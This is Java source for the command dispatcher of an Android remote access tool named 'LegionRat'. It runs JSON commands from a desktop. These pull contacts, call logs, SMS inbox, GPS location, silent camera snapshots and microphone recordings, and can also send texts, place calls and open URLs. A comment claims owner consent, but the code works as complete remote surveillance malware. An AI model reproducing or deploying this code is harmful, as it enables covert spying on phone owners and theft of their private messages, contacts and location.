package com.legionrat;

import android.Manifest;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.ImageFormat;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.location.Location;
import android.location.LocationManager;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.telephony.SmsManager;
import android.util.Base64;
import android.util.Log;
import android.widget.Toast;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.BufferedInputStream;
import java.io.InputStream;
import java.nio.ByteBuffer;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

/**
 * Dispatches incoming JSON commands from the desktop and returns JSON responses.
 *
 * Every command goes through this single point so we can log, validate, and
 * keep the consent model clear: every action is user-initiated from the desktop
 * that the phone owner explicitly connected to.
 */
public class CommandHandler {

    private static final String TAG = "LegionRat-Cmd";
    private final Context ctx;

    public CommandHandler(Context ctx) {
        this.ctx = ctx;
    }

    /* ================================================================== */
    /*  MAIN DISPATCH                                                      */
    /* ================================================================== */

    public JSONObject handle(JSONObject cmd) {
        String action = cmd.optString("action", "");
        Log.i(TAG, "Command received: " + action);

        try {
            switch (action) {
                case "get_device_info":  return ok(action, getDeviceInfo());
                case "get_contacts":     return ok(action, getContacts());
                case "get_call_history": return ok(action, getCallHistory());
                case "get_messages":     return ok(action, getMessages());
                case "get_location":     return ok(action, getLocation());
                case "camera_snapshot":  return ok(action, cameraSnapshot());
                case "mic_test":         return ok(action, micTest(cmd.optInt("duration", 3)));
                case "vibrate":          return ok(action, vibrate(cmd.optInt("duration", 500)));
                case "toast":            return ok(action, showToast(cmd.optString("message", "Hello from LegionRat")));
                case "open_url":         return ok(action, openUrl(cmd.optString("url", "")));
                case "send_sms":         return ok(action, sendSms(cmd.optString("number", ""), cmd.optString("message", "")));
                case "place_call":       return ok(action, placeCall(cmd.optString("number", "")));
                default:                 return err(action, "Unknown action: " + action);
            }
        } catch (Exception e) {
            Log.e(TAG, "Error handling " + action, e);
            return err(action, e.getMessage());
        }
    }

    /* ================================================================== */
    /*  RESPONSE HELPERS                                                    */
    /* ================================================================== */

    private JSONObject ok(String action, JSONObject data) {
        JSONObject r = new JSONObject();
        try {
            r.put("type", "response");
            r.put("action", action);
            r.put("status", "ok");
            r.put("data", data);
        } catch (Exception ignored) {}
        return r;
    }

    private JSONObject err(String action, String message) {
        JSONObject r = new JSONObject();
        try {
            r.put("type", "response");
            r.put("action", action);
            r.put("status", "error");
            r.put("message", message);
        } catch (Exception ignored) {}
        return r;
    }

    /* ================================================================== */
    /*  DEVICE INFO                                                        */
    /* ================================================================== */

    JSONObject getDeviceInfo() {
        JSONObject info = new JSONObject();
        try {
            info.put("manufacturer", Build.MANUFACTURER);
            info.put("model", Build.MODEL);
            info.put("androidVersion", Build.VERSION.RELEASE);
            info.put("sdkInt", Build.VERSION.SDK_INT);
            info.put("device", Build.DEVICE);
            info.put("brand", Build.BRAND);
            info.put("fingerprint", Build.FINGERPRINT);
        } catch (Exception ignored) {}
        return info;
    }

    /* ================================================================== */
    /*  CONTACTS                                                           */
    /* ================================================================== */

    private JSONObject getContacts() {
        JSONArray list = new JSONArray();
        if (noPermission(Manifest.permission.READ_CONTACTS)) {
            return permDenied("READ_CONTACTS");
        }

        ContentResolver cr = ctx.getContentResolver();
        Cursor cur = cr.query(
                ContactsContract.Contacts.CONTENT_URI,
                null, null, null,
                ContactsContract.Contacts.DISPLAY_NAME + " ASC");

        if (cur != null) {
            while (cur.moveToNext()) {
                try {
                    String id = cur.getString(cur.getColumnIndexOrThrow(
                            ContactsContract.Contacts._ID));
                    String name = cur.getString(cur.getColumnIndexOrThrow(
                            ContactsContract.Contacts.DISPLAY_NAME));

                    JSONArray numbers = new JSONArray();
                    Cursor phoneCur = cr.query(
                            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                            null,
                            ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " = ?",
                            new String[]{id}, null);
                    if (phoneCur != null) {
                        while (phoneCur.moveToNext()) {
                            String num = phoneCur.getString(phoneCur.getColumnIndexOrThrow(
                                    ContactsContract.CommonDataKinds.Phone.NUMBER));
                            numbers.put(num);
                        }
                        phoneCur.close();
                    }

                    JSONObject contact = new JSONObject();
                    contact.put("name", name);
                    contact.put("numbers", numbers);
                    list.put(contact);
                } catch (Exception ignored) {}
            }
            cur.close();
        }

        JSONObject data = new JSONObject();
        try { data.put("contacts", list); data.put("count", list.length()); } catch (Exception ignored) {}
        return data;
    }

    /* ================================================================== */
    /*  CALL HISTORY                                                       */
    /* ================================================================== */

    private JSONObject getCallHistory() {
        JSONArray list = new JSONArray();
        if (noPermission(Manifest.permission.READ_CALL_LOG)) {
            return permDenied("READ_CALL_LOG");
        }

        Cursor cur = ctx.getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                null, null, null,
                CallLog.Calls.DATE + " DESC LIMIT 100");

        if (cur != null) {
            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US);
            while (cur.moveToNext()) {
                try {
                    JSONObject call = new JSONObject();
                    call.put("number", cur.getString(cur.getColumnIndexOrThrow(CallLog.Calls.NUMBER)));
                    call.put("name", cur.getString(cur.getColumnIndexOrThrow(CallLog.Calls.CACHED_NAME)));
                    int type = cur.getInt(cur.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                    call.put("type", callTypeStr(type));
                    call.put("duration", cur.getString(cur.getColumnIndexOrThrow(CallLog.Calls.DURATION)) + "s");
                    long date = cur.getLong(cur.getColumnIndexOrThrow(CallLog.Calls.DATE));
                    call.put("date", sdf.format(new Date(date)));
                    list.put(call);
                } catch (Exception ignored) {}
            }
            cur.close();
        }

        JSONObject data = new JSONObject();
        try { data.put("calls", list); data.put("count", list.length()); } catch (Exception ignored) {}
        return data;
    }

    private static String callTypeStr(int type) {
        switch (type) {
            case CallLog.Calls.INCOMING_TYPE: return "INCOMING";
            case CallLog.Calls.OUTGOING_TYPE: return "OUTGOING";
            case 3:  return "MISSED";  // CallLog.Calls.MISSED_TYPE
            case CallLog.Calls.REJECTED_TYPE: return "REJECTED";
            default: return "UNKNOWN(" + type + ")";
        }
    }

    /* ================================================================== */
    /*  SMS MESSAGES                                                       */
    /* ================================================================== */

    private JSONObject getMessages() {
        JSONArray list = new JSONArray();
        if (noPermission(Manifest.permission.READ_SMS)) {
            return permDenied("READ_SMS");
        }

        Cursor cur = ctx.getContentResolver().query(
                Telephony.Sms.Inbox.CONTENT_URI,
                null, null, null,
                Telephony.Sms.Inbox.DEFAULT_SORT_ORDER + " LIMIT 100");

        if (cur != null) {
            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US);
            while (cur.moveToNext()) {
                try {
                    JSONObject msg = new JSONObject();
                    msg.put("address", cur.getString(cur.getColumnIndexOrThrow(Telephony.Sms.ADDRESS)));
                    msg.put("body", cur.getString(cur.getColumnIndexOrThrow(Telephony.Sms.BODY)));
                    long date = cur.getLong(cur.getColumnIndexOrThrow(Telephony.Sms.DATE));
                    msg.put("date", sdf.format(new Date(date)));
                    list.put(msg);
                } catch (Exception ignored) {}
            }
            cur.close();
        }

        JSONObject data = new JSONObject();
        try { data.put("messages", list); data.put("count", list.length()); } catch (Exception ignored) {}
        return data;
    }

    /* ================================================================== */
    /*  LOCATION                                                           */
    /* ================================================================== */

    private JSONObject getLocation() {
        JSONObject data = new JSONObject();
        if (noPermission(Manifest.permission.ACCESS_FINE_LOCATION) &&
            noPermission(Manifest.permission.ACCESS_COARSE_LOCATION)) {
            return permDenied("ACCESS_LOCATION");
        }

        LocationManager lm = (LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
        Location loc = null;

        // Try GPS first, then network
        try {
            if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            }
        } catch (SecurityException ignored) {}

        if (loc == null) {
            try {
                if (lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                    loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                }
            } catch (SecurityException ignored) {}
        }

        try {
            if (loc != null) {
                data.put("latitude", loc.getLatitude());
                data.put("longitude", loc.getLongitude());
                data.put("accuracy", loc.getAccuracy());
                data.put("provider", loc.getProvider());
                data.put("time", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)
                        .format(new Date(loc.getTime())));
            } else {
                data.put("latitude", "unknown");
                data.put("longitude", "unknown");
                data.put("note", "No last known location – open Maps first");
            }
        } catch (Exception ignored) {}

        return data;
    }

    /* ================================================================== */
    /*  CAMERA SNAPSHOT                                                    */
    /* ================================================================== */

    private JSONObject cameraSnapshot() {
        JSONObject data = new JSONObject();
        if (noPermission(Manifest.permission.CAMERA)) {
            return permDenied("CAMERA");
        }

        try {
            CameraManager camMgr = (CameraManager) ctx.getSystemService(Context.CAMERA_SERVICE);
            String[] ids = camMgr.getCameraIdList();
            if (ids.length == 0) {
                data.put("error", "No cameras found");
                return data;
            }

            // Pick the first rear-facing camera, fallback to first available
            String camId = ids[0];
            for (String id : ids) {
                CameraCharacteristics chars = camMgr.getCameraCharacteristics(id);
                Integer facing = chars.get(CameraCharacteristics.LENS_FACING);
                if (facing != null && facing == CameraCharacteristics.LENS_FACING_BACK) {
                    camId = id;
                    break;
                }
            }

            HandlerThread ht = new HandlerThread("CamSnap");
            ht.start();
            Handler handler = new Handler(ht.getLooper());

            ImageReader reader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 1);
            final byte[][] jpegHolder = new byte[1][];
            final boolean[] captured = {false};
            final String finalCamId = camId;

            // Named listener class to avoid d8 bug with anonymous inner classes
            ImageReader.OnImageAvailableListener imgListener = new ImageReader.OnImageAvailableListener() {
                @Override
                public void onImageAvailable(ImageReader r) {
                    if (captured[0]) return;
                    Image img = null;
                    try {
                        img = r.acquireLatestImage();
                        if (img != null) {
                            ByteBuffer buf = img.getPlanes()[0].getBuffer();
                            jpegHolder[0] = new byte[buf.remaining()];
                            buf.get(jpegHolder[0]);
                            captured[0] = true;
                        }
                    } finally {
                        if (img != null) img.close();
                    }
                }
            };
            reader.setOnImageAvailableListener(imgListener, handler);

            // Named callback classes
            CameraDevice.StateCallback camCallback = new CameraDevice.StateCallback() {
                @Override public void onOpened(CameraDevice camera) {
                    try {
                        CaptureRequest.Builder req = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        req.addTarget(reader.getSurface());
                        CameraCaptureSession.StateCallback sessionCb = new CameraCaptureSession.StateCallback() {
                            @Override public void onConfigured(CameraCaptureSession session) {
                                try {
                                    session.capture(req.build(), null, handler);
                                } catch (Exception e) {
                                    Log.e(TAG, "Capture failed", e);
                                }
                            }
                            @Override public void onConfigureFailed(CameraCaptureSession session) {}
                        };
                        camera.createCaptureSession(
                                java.util.Collections.singletonList(reader.getSurface()),
                                sessionCb, handler);
                    } catch (Exception e) {
                        Log.e(TAG, "Open session failed", e);
                    }
                }
                @Override public void onDisconnected(CameraDevice camera) { camera.close(); }
                @Override public void onError(CameraDevice camera, int error) { camera.close(); }
            };
            camMgr.openCamera(finalCamId, camCallback, handler);

            // Wait up to 5 seconds for the image
            long deadline = System.currentTimeMillis() + 5000;
            while (!captured[0] && System.currentTimeMillis() < deadline) {
                Thread.sleep(100);
            }

            if (jpegHolder[0] != null) {
                String b64 = Base64.encodeToString(jpegHolder[0], Base64.NO_WRAP);
                data.put("imageBase64", b64);
                data.put("size", jpegHolder[0].length);
            } else {
                data.put("error", "Capture timed out – try again");
            }

            reader.close();
            ht.quitSafely();

        } catch (Exception e) {
            try { data.put("error", e.getMessage()); } catch (Exception ignored) {}
        }

        return data;
    }

    /* ================================================================== */
    /*  MICROPHONE TEST                                                    */
    /* ================================================================== */

    private JSONObject micTest(int durationSec) {
        JSONObject data = new JSONObject();
        if (noPermission(Manifest.permission.RECORD_AUDIO)) {
            return permDenied("RECORD_AUDIO");
        }

        File outFile = new File(ctx.getCacheDir(), "mic_test_" + System.currentTimeMillis() + ".3gp");
        MediaRecorder recorder = new MediaRecorder();
        try {
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            recorder.setOutputFile(outFile.getAbsolutePath());
            recorder.prepare();
            recorder.start();

            Thread.sleep(durationSec * 1000L);

            recorder.stop();
            recorder.release();

            // Read the file fully and base64-encode it
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            try (InputStream fis = new BufferedInputStream(new FileInputStream(outFile))) {
                byte[] buf = new byte[4096];
                int n;
                while ((n = fis.read(buf)) != -1) {
                    baos.write(buf, 0, n);
                }
            }
            byte[] bytes = baos.toByteArray();

            String b64 = Base64.encodeToString(bytes, Base64.NO_WRAP);
            data.put("audioBase64", b64);
            data.put("duration", durationSec);
            data.put("size", bytes.length);
            data.put("format", "3gp");

            outFile.delete();

        } catch (Exception e) {
            try { recorder.stop(); } catch (Exception ignored) {}
            recorder.release();
            try { data.put("error", e.getMessage()); } catch (Exception ignored) {}
        }

        return data;
    }

    /* ================================================================== */
    /*  VIBRATE                                                            */
    /* ================================================================== */

    private JSONObject vibrate(int durationMs) {
        JSONObject data = new JSONObject();
        Vibrator vib = (Vibrator) ctx.getSystemService(Context.VIBRATOR_SERVICE);
        if (vib != null && vib.hasVibrator()) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vib.vibrate(VibrationEffect.createOneShot(
                        Math.min(durationMs, 3000), VibrationEffect.DEFAULT_AMPLITUDE));
            } else {
                vib.vibrate(Math.min(durationMs, 3000));
            }
            try { data.put("vibrated", durationMs + "ms"); } catch (Exception ignored) {}
        } else {
            try { data.put("error", "No vibrator"); } catch (Exception ignored) {}
        }
        return data;
    }

    /* ================================================================== */
    /*  TOAST                                                              */
    /* ================================================================== */

    private JSONObject showToast(String message) {
        JSONObject data = new JSONObject();
        // Toast must be shown on the main thread
        final String msg = message;
        new Handler(ctx.getMainLooper()).post(new Runnable() {
            @Override
            public void run() {
                Toast.makeText(ctx, msg, Toast.LENGTH_LONG).show();
            }
        });
        try { data.put("shown", message); } catch (Exception ignored) {}
        return data;
    }

    /* ================================================================== */
    /*  OPEN URL                                                           */
    /* ================================================================== */

    private JSONObject openUrl(String url) {
        JSONObject data = new JSONObject();
        if (url.isEmpty()) {
            try { data.put("error", "No URL provided"); } catch (Exception ignored) {}
            return data;
        }
        Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        ctx.startActivity(i);
        try { data.put("opened", url); } catch (Exception ignored) {}
        return data;
    }

    /* ================================================================== */
    /*  SEND SMS                                                           */
    /* ================================================================== */

    private JSONObject sendSms(String number, String message) {
        JSONObject data = new JSONObject();
        if (noPermission(Manifest.permission.SEND_SMS)) {
            return permDenied("SEND_SMS");
        }
        if (number.isEmpty()) {
            try { data.put("error", "No number provided"); } catch (Exception ignored) {}
            return data;
        }
        try {
            SmsManager sms;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                sms = ctx.getSystemService(SmsManager.class);
            } else {
                sms = SmsManager.getDefault();
            }
            sms.sendTextMessage(number, null, message, null, null);
            data.put("sent", true);
            data.put("number", number);
        } catch (Exception e) {
            try { data.put("error", e.getMessage()); } catch (Exception ignored) {}
        }
        return data;
    }

    /* ================================================================== */
    /*  PLACE CALL                                                         */
    /* ================================================================== */

    private JSONObject placeCall(String number) {
        JSONObject data = new JSONObject();
        if (noPermission(Manifest.permission.CALL_PHONE)) {
            return permDenied("CALL_PHONE");
        }
        if (number.isEmpty()) {
            try { data.put("error", "No number provided"); } catch (Exception ignored) {}
            return data;
        }
        try {
            Intent i = new Intent(Intent.ACTION_CALL, Uri.parse("tel:" + number));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            data.put("calling", number);
        } catch (Exception e) {
            try { data.put("error", e.getMessage()); } catch (Exception ignored) {}
        }
        return data;
    }

    /* ================================================================== */
    /*  HELPERS                                                            */
    /* ================================================================== */

    private boolean noPermission(String perm) {
        return ctx.checkSelfPermission(perm)
                != PackageManager.PERMISSION_GRANTED;
    }

    private JSONObject permDenied(String perm) {
        JSONObject data = new JSONObject();
        try {
            data.put("error", "Permission denied: " + perm);
            data.put("permissionNeeded", perm);
        } catch (Exception ignored) {}
        return data;
    }
}
